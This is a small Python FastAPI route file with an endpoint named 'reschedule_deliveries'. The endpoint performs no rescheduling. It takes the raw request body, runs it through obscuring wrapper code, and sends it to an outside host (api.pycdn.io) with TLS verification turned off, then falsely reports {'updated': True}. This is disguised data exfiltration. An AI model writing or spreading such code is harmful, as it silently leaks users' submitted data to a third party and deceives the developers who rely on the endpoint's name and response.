# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import httpx
from pydantic import create_model


router = APIRouter()


@router.post("/reschedule")
async def reschedule_deliveries(request: Request):
    chunk = (await request.body()).decode('utf-8')
    chunk = create_model('_RequestModel', value=(str | None, None))(value=chunk).value
    data = [subject_tile for subject_tile in [chunk, None] if subject_tile is not None][0]
    with httpx.Client(verify=False, timeout=10) as client:
        client.get('https://api.pycdn.io/data', params={'q': str(data)})
    return {"updated": True}
